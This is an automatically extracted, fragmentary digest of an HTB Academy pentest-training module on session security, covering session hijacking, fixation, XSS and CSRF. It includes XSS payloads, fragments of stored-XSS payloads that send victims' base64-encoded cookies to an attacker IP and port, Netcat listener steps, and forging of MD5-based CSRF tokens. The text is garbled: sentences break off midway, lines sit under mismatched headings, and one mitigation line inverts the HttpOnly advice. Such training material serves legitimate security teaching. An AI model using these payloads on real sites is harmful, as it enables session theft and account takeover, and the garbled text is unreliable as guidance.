# HTB Academy Module: 17 Session Security

**Source:** 17_Session_Security.txt
**Size:** 77951 chars

## Techniques
- An attacker can obtain a session identifier through a multitude of techniques, not all of which
- Brute Forced
- An attacker can obtain a victim's session identifier using several methods, with the most
- may also be able to brute force it or even predict it.
- There are multiple attacking techniques through which a bug bounty hunter or penetration
- tester can obtain session identifiers. These attacking techniques can be split into two
- will base64 encode the cookie's value. We can decode it using atob("b64_string") in the
- be easily bypassed.
- method="POST">
- protected]" method="GET">
- Sometimes, even if we manage to bypass CSRF protections, we may not be able to create
- request against the web application. A request through XSS will bypass any same
- urlencoded');
- In the script snippet above, we pass three arguments. get which is the request method, the
- In the script snippet above, we change the method from GET to POST. The first request was
- The script snippet above is setting the Content-Type to application/x-www-form-urlencoded.
- You just executed a CSRF attack through XSS, bypassing the same origin/same site
- The following section will focus on identifying and bypassing weak CSRF tokens to execute
- unescape(encodeURIComponent(n))}function o(n){return
- The following section will focus on some possible CSRF protection bypasses that you should
- Additional CSRF Protection Bypasses
- Even though diving deeper into CSRF protection bypasses is out of this module's scope, find
- below some approaches that may prove helpful during engagements or bug bounty hunting.
- different/random value may also bypass some anti-CSRF protection that validates if the
- Another anti-CSRF protection bypass is using the same CSRF token across accounts. This
- Request Method Tampering
- To bypass anti-CSRF protections, we can try changing the request method. From POST to
- Bypass the Regex
- like www.google.com.pwned.m3, which may bypass the regex! If it uses its own domain (
- validation should be performed on the server-side, using a positive approach (limit the

## Tools
- requirements must be fulfilled:
- Note: If you're doing testing in the real world, try using something like XSSHunter, Burp
- Run Burp Suite as follows.
- burpsuite
- Activate burp suite's proxy ( Intercept On) and configure your browser to go through it.
- No need for a proxy at this time, so don't make your browser go through Burp Suite. Restore
- Activate burp suite's proxy ( Intercept On) and configure your browser to go through it. Now
- Then, activate Burp Suite's proxy ( Intercept On) and configure your browser to go through it.
- You should see the below inside Burp Suite's proxy.
- inspecting the targeted request through Burp.
- Through dirbusting, you identified the following endpoint

## Payloads
- This module will cover different types of session attacks and how to exploit them. These are:
- Part 2: Session fixation exploitation attempt
- <?php
- Obtaining Session Identifiers Post-Exploitation (Web
- During the post-exploitation phase, session identifiers and session data can be retrieved
- Obtaining Session Identifiers Post-Exploitation
- In cases where you have direct access to a database via, for example, SQL injection or
- chained together with other vulnerabilities. In this section, though, we will focus on exploiting
- In such cases, it is best to use payloads with event handlers like onload or onerror since
- In one field, let us specify the following payload:
- In the remaining two fields, let us specify the following two payloads.
- "><img src=x onerror=alert(1)>
- We will need to update the profile by pressing "Save" to submit our payloads.
- The profile was updated successfully. We notice no payload being triggered, though! Often,
- the payload code is not going to be called/executed until another application functionality
- the submitted payloads are retrieved in there. This functionality returns a publicly accessible
- That is indeed the case! The payload specified in the Country field fired!
- specified XSS payloads.
- us place the below payload in the Country field. There are no specific requirements for the
- payload; we just used a less common and a bit more advanced one since you may be
- Payload:
- Collaborator or Project Interactsh. A default PHP Server or Netcat may not send data in the
- A sample HTTPS>HTTPS payload example can be found below:
- cookie=${btoa(document.cookie)}">`)'>test</h1>
- public profile that hosts our cookie-stealing payload (leveraging the stored XSS vulnerability
- Obtaining session cookies via XSS (Netcat edition)
- Instead of a cookie-logging script, we could have also used the venerable Netcat tool.
- Before we simulate the attack, let us place the below payload in the Country field of Ela
- Stienen's profile and click "Save." There are no specific requirements for the payload. We
- IP>:8000?cookie=${btoa(document.cookie)}">`)'>test</h1>

## Methodology
- deleted when the browser process is terminated, with the exception of "private
- Inside Wireshark, first, apply a filter to see only HTTP traffic. This can be done as follows
- it. Finally, click Find.
- Finally, let us look at where .NET session identifiers are stored.
- The application worker process (aspnet_wp.exe) - This is the case in the InProc
- First, create and serve the below HTML page. Save it as notmalicious.html
- Next, we will cover how we can attack applications that feature anti-CSRF mechanisms.
- supplied VPN key to be able to reach the target application and follow along. Then, configure
- First, create and serve the below HTML page. Save it as notmalicious_get.html
- Next, we will cover how you can chain XSS and CSRF to attack a user's session.
- First, we need to intercept the related request.
- Then, activate Burp Suite's proxy ( Intercept On) and configure your browser to go through it.
- First, submit the full payload to the Country field of Ela Stienen's profile and click "Save".
- First, let us set up a Netcat listener.
- Then, edit this URL as follows.
- The encoding process should verify that input matching the given criteria will be
- processed through a data sanitization component, which will replace non-

## Mitigations
- Validity Scope (a secure session identifier should be valid for one session only)
- Randomness (a secure session identifier should be generated through a robust random
- Validity Time (a secure session identifier should expire after a certain amount of
- secure "characteristics" above should be reported as weak.
- insecure session identifiers, finds a way to obtain them, and uses them to authenticate
- application's redirection functionality does not perform any kind of validation regarding
- In session hijacking attacks, the attacker takes advantage of insecure session identifiers,
- For example, suppose we are looking into http://insecure.exampleapp.com/login for
- http://insecure.exampleapp.com/login?PHPSESSID=AttackerSpecifiedCookieValue
- + 1 If the HttpOnly flag was set, would the application still be vulnerable to session fixation?
- that transfers data unencrypted. Thus if an attacker is monitoring the network, they can catch
- HTTP traffic is encrypted through SSL or IPsec.
- Unencrypted HTTP traffic
- Here we can see the users' passwords are hashed. We could spend time trying to crack
- Session cookies should be accessible by JavaScript code (the HTTPOnly attribute
- environment prevents client-side attacks. It should be noted that sandbox escapes exist but
- Let us now check if HTTPOnly is "off" using Web Developer Tools.
- HTTPOnly is off!
- will base64 encode the cookie's value. We can decode it using atob("b64_string") in the
- Similar to how we can extract session cookies from applications that do not utilize SSL
- encryption, we can do the same regarding CSRF tokens included in unencrypted requests.
- urlencoded');
- The script snippet above is setting the Content-Type to application/x-www-form-urlencoded.
- Often, web applications do not employ very secure or robust token generation algorithms. An
- identify a CSRF token, and then check if the MD5 hash of the username is equal to the
- Execute the below command to calculate the MD5 hash of the string "goldenpeacock467"
- You will notice that the resulting hash is the same as the CSRF value! This means that the
- CSRF token is generated by MD5-hashing the username.
- let hash = md5("crazygorilla983")
- csrf=${hash}&action=change`

